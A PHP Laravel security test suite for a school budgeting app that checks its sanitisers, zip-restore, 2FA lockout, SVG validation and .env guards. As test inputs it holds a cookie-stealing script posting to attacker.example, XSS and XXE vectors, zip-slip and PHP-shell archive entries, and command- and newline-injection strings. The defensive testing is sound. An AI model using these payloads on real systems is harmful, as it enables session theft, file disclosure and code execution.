<?php

namespace Tests\Feature;

use App\Http\Controllers\DatabaseController;
use App\Models\BkuAuditLog;
use App\Models\KodeKegiatan;
use App\Models\Penganggaran;
use App\Models\RekeningBelanja;
use App\Models\Rkas;
use App\Models\SekolahProfile;
use App\Models\User;
use App\Services\Ai\AiLlmService;
use App\Services\NetworkAccessService;
use App\Support\PdfHtmlSanitizer;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\RateLimiter;
use InvalidArgumentException;
use ReflectionMethod;
use Tests\TestCase;
use ZipArchive;

class SecurityHardeningPhase2Test extends TestCase
{
    use RefreshDatabase;

    private function createSekolah(): SekolahProfile
    {
        return SekolahProfile::create([
            'nama_sekolah' => 'SDN Keamanan Fase 2',
            'npsn' => '20208888',
            'status_sekolah' => 'Negeri',
            'jenjang_sekolah' => 'SD',
            'kelurahan_desa' => 'Sukamaju',
            'kecamatan' => 'Cibadak',
            'kabupaten_kota' => 'Kab. Sukabumi',
            'provinsi' => 'Jawa Barat',
            'alamat' => 'Jl. Merdeka No. 2',
        ]);
    }

    public function test_ai_report_html_sanitizer_strips_xss_while_preserving_safe_tailwind_markup(): void
    {
        $dirty = <<<'HTML'
```html
<div class="p-4 bg-white rounded-xl" onclick="alert(1)" data-evil="x">
    <h2 class="text-xl font-bold">Ringkasan</h2>
    <script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>
    <img src="x" onerror="alert('xss')" />
    <iframe srcdoc="<script>alert(2)</script>"></iframe>
    <svg onload="alert(3)"><circle r="10"/></svg>
    <a href="javascript:alert(4)">Klik</a>
    <table class="w-full"><thead scope="col"><tr><th colspan="2" scope="col">Uraian</th></tr></thead><tbody><tr><td rowspan="1">ATK</td><td>Rp 100.000</td></tr></tbody></table>
</div>
```
HTML;

        $clean = PdfHtmlSanitizer::sanitizeAiReportHtml($dirty);

        $this->assertStringNotContainsString('<script', $clean);
        $this->assertStringNotContainsString('<iframe', $clean);
        $this->assertStringNotContainsString('<svg', $clean);
        $this->assertStringNotContainsString('onerror', $clean);
        $this->assertStringNotContainsString('onclick', $clean);
        $this->assertStringNotContainsString('javascript:', $clean);
        $this->assertStringNotContainsString('```', $clean);
        $this->assertStringContainsString('class="p-4 bg-white rounded-xl"', $clean);
        $this->assertStringContainsString('<th colspan="2" scope="col">Uraian</th>', $clean);
        $this->assertStringContainsString('Klik', $clean);
    }

    public function test_rkas_ai_review_endpoint_sanitizes_llm_html_and_hides_raw_exceptions(): void
    {
        $user = User::factory()->create([
            'role' => 'bendahara',
            'ai_provider' => 'deepseek',
            'deepseek_api_key' => 'sk-test-key-123',
        ]);
        $sekolah = $this->createSekolah();
        $penganggaran = Penganggaran::create([
            'sekolah_id' => $sekolah->id,
            'pagu_anggaran' => 10000000,
            'tahun_anggaran' => 2026,
            'kepala_sekolah' => 'Kepala',
            'nip_kepala_sekolah' => '197001012000011001',
            'sk_kepala_sekolah' => 'SK-1',
            'tanggal_sk_kepala_sekolah' => '2026-01-01',
            'bendahara' => 'Bendahara',
            'nip_bendahara' => '198001012005012001',
            'sk_bendahara' => 'SK-2',
            'tanggal_sk_bendahara' => '2026-01-01',
            'komite' => 'Komite',
            'status_persetujuan' => 'disetujui',
            'tanggal_persetujuan' => now(),
        ]);
        $kegiatan = KodeKegiatan::create([
            'tahun' => 2026,
            'kode' => '01.01.01',
            'program' => 'Program',
            'sub_program' => 'Sub',
            'uraian' => 'Uraian',
        ]);
        $rekening = RekeningBelanja::create([
            'tahun' => 2026,
            'kode_rekening' => '5.1.02.01.01.0024',
            'rincian_objek' => 'ATK',
            'kategori' => 'Operasi',
        ]);
        Rkas::create([
            'penganggaran_id' => $penganggaran->id,
            'kode_id' => $kegiatan->id,
            'kode_rekening_id' => $rekening->id,
            'uraian' => 'Kertas HVS',
            'harga_satuan' => 50000,
            'bulan' => 'Januari',
            'jumlah' => 2,
            'satuan' => 'Rim',
        ]);

        $mockLlm = $this->createMock(AiLlmService::class);
        $mockLlm->expects($this->exactly(2))
            ->method('callChatForUser')
            ->willReturnOnConsecutiveCalls(
                [
                    'success' => true,
                    'content' => '<div class="p-4" onmouseover="alert(9)"><script>evil()</script><p>Analisis aman</p></div>',
                    'provider_label' => 'DeepSeek',
                ],
                $this->throwException(new \RuntimeException('SQLSTATE[HY000] internal secret credentials'))
            );
        $this->app->instance(AiLlmService::class, $mockLlm);

        $res = $this->actingAs($user)->postJson(route('rkas.ai-executive-review', $penganggaran->id));
        $res->assertOk();
        $res->assertJsonPath('success', true);
        $analysis = (string) $res->json('analysis');
        $this->assertStringNotContainsString('<script', $analysis);
        $this->assertStringNotContainsString('onmouseover', $analysis);
        $this->assertStringContainsString('Analisis aman', $analysis);

        $errRes = $this->actingAs($user)->postJson(route('rkas.ai-executive-review', $penganggaran->id));
        $errRes->assertStatus(500);
        $this->assertStringNotContainsString('secret credentials', (string) $errRes->json('message'));
    }

    public function test_database_controller_blocks_zip_slip_symlinks_php_files_and_unlisted_binaries(): void
    {
        $tempRoot = sys_get_temp_dir().DIRECTORY_SEPARATOR.'sikas_zip_sec_'.str_replace('.', '', uniqid('', true));
        @mkdir($tempRoot, 0777, true);

        try {
            $zipPath = $tempRoot.DIRECTORY_SEPARATOR.'restore.zip';
            $targetDir = $tempRoot.DIRECTORY_SEPARATOR.'extracted';
            $escapedFile = $tempRoot.DIRECTORY_SEPARATOR.'pwned.php';

            $zip = new ZipArchive;
            $this->assertTrue($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE));
            $zip->addFromString('storage/../../pwned.php', '<?php echo "evil";');
            $zip->addFromString('storage/shell.php', '<?php phpinfo();');
            $zip->addFromString('storage/win_bypass.php.', '<?php phpinfo();');
            $zip->addFromString('storage/win_ads.txt:stream', 'ads');
            $zip->addFromString('storage/nested/.htaccess', 'Deny from all');
            $zip->addFromString('storage/sym_link', '/etc/passwd');
            $zip->setExternalAttributesName('storage/sym_link', ZipArchive::OPSYS_UNIX, 0120777 << 16);
            $zip->addFromString('storage/valid/note.txt', 'ok-content');
            $zip->close();

            $readZip = new ZipArchive;
            $this->assertTrue($readZip->open($zipPath));

            $controller = app(DatabaseController::class);
            $method = new ReflectionMethod(DatabaseController::class, 'extractZipSubdir');
            $method->setAccessible(true);

            $count = $method->invoke($controller, $readZip, 'storage', $targetDir);
            $readZip->close();

            $this->assertSame(1, $count);
            $this->assertFileDoesNotExist($escapedFile);
            $this->assertFileDoesNotExist($targetDir.DIRECTORY_SEPARATOR.'shell.php');
            $this->assertFileDoesNotExist($targetDir.DIRECTORY_SEPARATOR.'win_bypass.php.');
            $this->assertFileDoesNotExist($targetDir.DIRECTORY_SEPARATOR.'win_ads.txt');
            $this->assertFileDoesNotExist($targetDir.DIRECTORY_SEPARATOR.'nested'.DIRECTORY_SEPARATOR.'.htaccess');
            $this->assertFileDoesNotExist($targetDir.DIRECTORY_SEPARATOR.'sym_link');
            $this->assertFileExists($targetDir.DIRECTORY_SEPARATOR.'valid'.DIRECTORY_SEPARATOR.'note.txt');
            $this->assertSame('ok-content', file_get_contents($targetDir.DIRECTORY_SEPARATOR.'valid'.DIRECTORY_SEPARATOR.'note.txt'));

            $this->assertStringContainsString('psql', $controller->getPostgresBinaryPath('psql', 'Linux'));
            $this->assertStringContainsString('pg_dump', $controller->getPostgresBinaryPath('pg_dump', 'Windows'));

            $this->expectException(InvalidArgumentException::class);
            $controller->getPostgresBinaryPath('psql & calc.exe', 'Windows');
        } finally {
            File::deleteDirectory($tempRoot);
        }
    }

    public function test_two_factor_security_code_is_hashed_supports_legacy_upgrade_and_enforces_lockout(): void
    {
        config()->set('security.two_factor.max_attempts', 5);
        config()->set('security.two_factor.decay_seconds', 900);

        $user = User::factory()->create([
            'password' => Hash::make('SecretPass123!'),
            'is_security_code_enabled' => true,
        ]);

        // 1. Generate security code -> tersimpan sebagai hash, bukan plaintext
        $genRes = $this->actingAs($user)->postJson(route('profile.generate-security-code'));
        $genRes->assertOk();
        $plainCode = (string) $genRes->json('code');
        $this->assertMatchesRegularExpression('/^\d{6}$/', $plainCode);

        $user->refresh();
        $this->assertNotSame($plainCode, $user->security_code);
        $this->assertTrue(Hash::check($plainCode, (string) $user->security_code));

        // Logout agar bisa menguji login end-to-end
        auth()->logout();
        $this->app['session']->invalidate();

        // Array payload pada security_code tidak boleh memicu HTTP 500 Array to string conversion
        $arrayRes = $this->post('/login', [
            'username' => $user->email,
            'password' => 'SecretPass123!',
            'security_code' => ['invalid'],
        ]);
        $arrayRes->assertSessionHasErrors('security_code');
        $this->assertGuest();

        // Logout agar bisa menguji login end-to-end (reset limiter setelah cek array)
        // 2. Uji lockout setelah 5 percobaan kode 2FA salah
        for ($i = 1; $i <= 5; $i++) {
            $failRes = $this->post('/login', [
                'username' => $user->email,
                'password' => 'SecretPass123!',
                'security_code' => '00000'.($i % 9 === 0 ? 1 : $i),
            ]);
            $failRes->assertSessionHasErrors('security_code');
            $this->assertGuest();
        }

        // Percobaan ke-6 harus terkunci meskipun kode yang dimasukkan benar
        $lockedRes = $this->post('/login', [
            'username' => $user->email,
            'password' => 'SecretPass123!',
            'security_code' => $plainCode,
        ]);
        $lockedRes->assertSessionHasErrors('security_code');
        $this->assertGuest();
        $this->assertStringContainsString(
            'Terlalu banyak percobaan',
            (string) session('errors')->first('security_code')
        );

        // Bersihkan limiter 2FA & login dengan kode benar -> sukses
        RateLimiter::clear('login-2fa-user:'.$user->id);
        RateLimiter::clear('login-2fa:'.$user->id.'|127.0.0.1');

        $okRes = $this->post('/login', [
            'username' => $user->email,
            'password' => 'SecretPass123!',
            'security_code' => $plainCode,
        ]);
        $okRes->assertRedirect(route('dashboard', absolute: false));
        $this->assertAuthenticatedAs($user);

        // 3. Uji kompatibilitas kode plaintext legacy + auto-upgrade ke hash saat login
        auth()->logout();
        $legacyUser = User::factory()->create([
            'password' => Hash::make('SecretPass123!'),
            'is_security_code_enabled' => true,
            'security_code' => '654321',
        ]);

        $legacyRes = $this->post('/login', [
            'username' => $legacyUser->email,
            'password' => 'SecretPass123!',
            'security_code' => '654321',
        ]);
        $legacyRes->assertRedirect(route('dashboard', absolute: false));
        $legacyUser->refresh();
        $this->assertNotSame('654321', $legacyUser->security_code);
        $this->assertTrue(Hash::check('654321', (string) $legacyUser->security_code));
    }

    public function test_svg_validator_and_save_builder_kop_reject_malicious_svg(): void
    {
        $cleanSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10" fill="#16a34a"/></svg>';
        $scriptSvg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>';
        $onloadSvg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><rect width="10" height="10"/></svg>';
        $foreignSvg = '<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil"></iframe></body></foreignObject></svg>';
        $xxeSvg = '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>';
        $externalCssUrlSvg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="fill:url(https://attacker.example/track)" width="10" height="10"/></svg>';
        $cssEscapeSvg = '<svg xmlns="http://www.w3.org/2000/svg"><style>.a{fill:u\72l(https://attacker.example/x)}</style><rect class="a" width="10" height="10"/></svg>';

        $this->assertTrue(PdfHtmlSanitizer::isSafeSvgContent($cleanSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($scriptSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($onloadSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($foreignSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($xxeSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($externalCssUrlSvg));
        $this->assertFalse(PdfHtmlSanitizer::isSafeSvgContent($cssEscapeSvg));

        $user = User::factory()->create(['role' => 'bendahara']);
        $sekolah = $this->createSekolah();

        $maliciousUpload = UploadedFile::fake()->createWithContent('evil.svg', $scriptSvg);
        $generatedKop = UploadedFile::fake()->image('kop.png', 200, 50);

        $res = $this->actingAs($user)->post(route('sekolah-profile.save-builder-kop', $sekolah->id), [
            'generated_kop' => $generatedKop,
            'logo_daerah' => $maliciousUpload,
            'kop_mode' => '1_logo',
            'kop_border' => 'double',
            'kop_teks_html' => '<p>PEMERINTAH KABUPATEN</p>',
        ]);

        $res->assertSessionHasErrors('logo_daerah');
    }

    public function test_network_access_service_blocks_env_newline_and_invalid_key_injection(): void
    {
        $tempRoot = sys_get_temp_dir().DIRECTORY_SEPARATOR.'sikas_env_sec_'.str_replace('.', '', uniqid('', true));
        @mkdir($tempRoot, 0777, true);
        file_put_contents($tempRoot.DIRECTORY_SEPARATOR.'.env', "APP_URL=http://localhost\n");

        $origPath = app()->environmentPath();
        $origFile = app()->environmentFile();
        app()->useEnvironmentPath($tempRoot);
        app()->loadEnvironmentFrom('.env');

        try {
            $service = app(NetworkAccessService::class);
            $service->updateEnvKeys([
                'APP_URL' => 'https://sikas.example.com',
                'FORCE_HTTPS' => 'true',
            ]);

            $saved = (string) file_get_contents($tempRoot.DIRECTORY_SEPARATOR.'.env');
            $this->assertStringContainsString('APP_URL=https://sikas.example.com', $saved);
            $this->assertStringContainsString('FORCE_HTTPS=true', $saved);

            $threwNewline = false;
            try {
                $service->updateEnvKeys([
                    'APP_URL' => "https://sikas.example.com\nAPP_DEBUG=true",
                ]);
            } catch (InvalidArgumentException) {
                $threwNewline = true;
            }
            $this->assertTrue($threwNewline, 'Expected newline injection in .env value to be rejected');

            $threwBadKey = false;
            try {
                $service->updateEnvKeys([
                    'bad-key' => 'value',
                ]);
            } catch (InvalidArgumentException) {
                $threwBadKey = true;
            }
            $this->assertTrue($threwBadKey, 'Expected invalid .env key name to be rejected');
        } finally {
            app()->useEnvironmentPath($origPath);
            app()->loadEnvironmentFrom($origFile);
            File::deleteDirectory($tempRoot);
        }
    }

    public function test_bku_audit_export_pdf_enforces_variant_isolation(): void
    {
        $user = User::factory()->create(['role' => 'bendahara']);
        $sekolah = $this->createSekolah();

        $kinerjaAudit = BkuAuditLog::create([
            'user_id' => $user->id,
            'sekolah_id' => $sekolah->id,
            'variant' => 'kinerja',
            'tab_type' => 'reg',
            'tahun' => 2026,
            'periode_type' => 'bulanan',
            'periode_key' => 'januari',
            'bulan' => 'Januari',
            'bulan_angka' => 1,
            'penganggaran_id' => 999,
            'compliance_score' => 95,
            'executive_summary' => 'Audit khusus kinerja',
            'findings' => [],
            'rules_checked' => [],
        ]);

        // Akses audit milik varian `kinerja` lewat route varian `reguler` harus ditolak (404)
        $res = $this->actingAs($user)->get(route('bku-audit.pdf', $kinerjaAudit->id));
        $res->assertNotFound();
    }

    public function test_public_htaccess_contains_dotfile_storage_php_and_svg_sandbox_hardening(): void
    {
        $htaccess = (string) file_get_contents(public_path('.htaccess'));

        $this->assertStringContainsString('RewriteRule "(^|/)\.(?!well-known/)" - [F,L]', $htaccess);
        $this->assertStringContainsString('RewriteRule ^storage/.*\.(php[0-9]?|phtml|phar)$ - [F,NC,L]', $htaccess);
        $this->assertStringContainsString('Require all denied', $htaccess);
        $this->assertStringContainsString("Header set Content-Security-Policy \"default-src 'none'; style-src 'unsafe-inline'; sandbox\"", $htaccess);
    }
}
